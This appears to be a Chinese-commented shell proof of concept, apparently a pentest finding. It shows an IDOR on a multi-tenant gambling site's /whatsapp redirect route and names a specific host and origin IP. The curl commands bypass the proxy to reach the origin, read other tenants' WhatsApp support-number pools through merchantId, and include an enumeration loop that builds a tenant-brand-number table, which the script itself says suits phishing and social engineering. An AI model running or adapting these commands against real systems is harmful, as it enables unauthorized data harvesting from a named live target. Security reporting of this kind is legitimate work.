# 场景：多租户博彩 SPA 把 WhatsApp 客服入口指到站内 /whatsapp 路由
#   前端 bundle 逻辑：_.getVar("whatsappURL") 以 "/whatsapp" 结尾时拼 "/"+n，
#   n = "Join" 或 localStorage 里的 REFERRERCODE
# 目标：证明该路由是服务端 wa.me 构造器 + 不做 Host↔merchantId 一致性校验 → 跨租户读客服号池
# 前置：零账号 / 零 Cookie / 零 token；必须直连源站（代理会改写 302 → 假阴性）

H='<TARGET_HOST>'; IP='<ORIGIN_IP>'      # 本实例 H=mrwin888.org  IP=47.84.198.177
C=(--noproxy '*' -s -D - -o /dev/null --resolve "$H:443:$IP")

# ── 判据一：路由真实存在，是服务端 wa.me 构造器（不是固定空响应 / SPA 兜底）──
curl "${C[@]}" -H "Host: spinaud.com" "https://$H/whatsapp/Join"
# 期望：HTTP/2 302
#       location: https://wa.me/601120670926?text=Join
#       cache-control: private, no-store, max-age=0
#       via: 1.1 Caddy

# ── 判据二（核心）：主站 Host 上换 merchantId 即读别家号池 ──────────────────
curl "${C[@]}" -H "Host: $H" "https://$H/whatsapp/Join?merchantId=288"
# 期望：302 location: https://wa.me/601120670926?text=Join      ← spinaud 租户
curl "${C[@]}" -H "Host: $H" "https://$H/whatsapp/Join?merchantId=313"
# 期望：302 location: https://wa.me/855967919503?text=Join       ← speedau.live 租户
# 号码池轮换（连发多次同一 merchantId）：
#   288 → 601120670926 / 601120672984 / 601120824375 / 601153660846
#   与 spinaud.live 首页 var WHATSAPP={"numbers":[...]} 逐项一致

# 空池与不存在的租户（两者不可区分，不能当存在性 oracle）：
curl "${C[@]}" -H "Host: $H" "https://$H/whatsapp/Join?merchantId=50238"   # → 200 / 0B
curl "${C[@]}" -H "Host: $H" "https://$H/whatsapp/Join?merchantId=99999"   # → 200 / 0B

# ── 判据三：text 段取路径末段（=前端 REFERRERCODE 语义，属设计功能非注入）──
curl "${C[@]}" -H "Host: spinaud.com" "https://$H/whatsapp/RF51323A093"
# 期望：302 location: https://wa.me/601120670926?text=RF51323A093

# ── 判据四：不是 WhatsApp/Meta 入站 webhook（原建号假设已证否）──────────────
curl "${C[@]}" -H "Host: spinaud.com" \
  "https://$H/whatsapp?hub.mode=subscribe&hub.verify_token=zzqx73074&hub.challenge=73074CH"
# 期望：302 location: https://wa.me/601120672984?text=Join
#       ← hub.* 参数被完全忽略、challenge 不回显 ⇒ 非 Meta webhook 验证端点
curl "${C[@]}" -H "Host: spinaud.com" -X POST "https://$H/whatsapp" \
  --data "from=61400000000&text=Join+SPINAUD"
# 期望：302，location 的 text 仍是路径末段（Join），body 被忽略
# GET /whatsapp.php → 404 | 36B "File not found."；/telegram /viber /line → 200 | 20B 空体（未实现）
# 参数覆盖 ?text= / ?number= / ?numbers= / ?url= / ?whatsappURL= → location 完全不变

# ── 回执分档 ───────────────────────────────────────────────────────────────
#   302 + location: https://wa.me/<号码>?text=<末段>  → 该 merchantId 号池非空（随机/轮换取号）
#   200 + 0B                                          → 该 merchantId 空池，或租户不存在
#   其它                                              → 换 Host/直连方式排错

# ── 枚举姿势（只读、无副作用）──────────────────────────────────────────────
#   for MID in <整数序列>; do
#     curl "${C[@]}" -H "Host: $H" "https://$H/whatsapp/Join?merchantId=$MID" | grep -i '^location'
#     sleep 2
#   done
#   产出「租户 ID → WhatsApp 客服号池」；与同站 CONFIG oracle
#   （GET /?merchantId=<MID> 读 merchant.name）合并即得「租户 ID → 品牌名 → 客服号」总表。
#   只记录不回落生成的 wa.me 链接，避免对真实客服号产生打扰。

# ── 失败时的常见原因 ───────────────────────────────────────────────────────
#   1) 走平台代理 → 302 被改写或连接失败；必须 --noproxy '*'（必要时 --resolve 到源站 IP）。
#   2) 想用 ?text=/?number= 覆盖 → 无效，text 只取路径末段。
#   3) 误判为 webhook 投递点 → 该路由只做出站 302，入站消息发生在 WhatsApp 平台侧，
#      from/text body 与 hub.* 一律被忽略，web 层没有建号入口。
#   4) 用 302/200 判租户存在性 → 空池与不存在租户都是 200/0B，二分不可靠。

# ── 影响与定级 ─────────────────────────────────────────────────────────────
#   low：泄露物为运营方客服号码 + 「品牌 ↔ 租户」映射，可用于社工话术映射、钓鱼链路
#   构造与资产扩线；未泄露用户数据、资金或会话。

# ── 证伪条件 ───────────────────────────────────────────────────────────────
#   若调用方 Host 的租户 numbers 非空时 /whatsapp 仍回 200/0B，或 Location 不以
#   https://wa.me/ 开头，或 text 不随路径末段变化，则本结论不成立。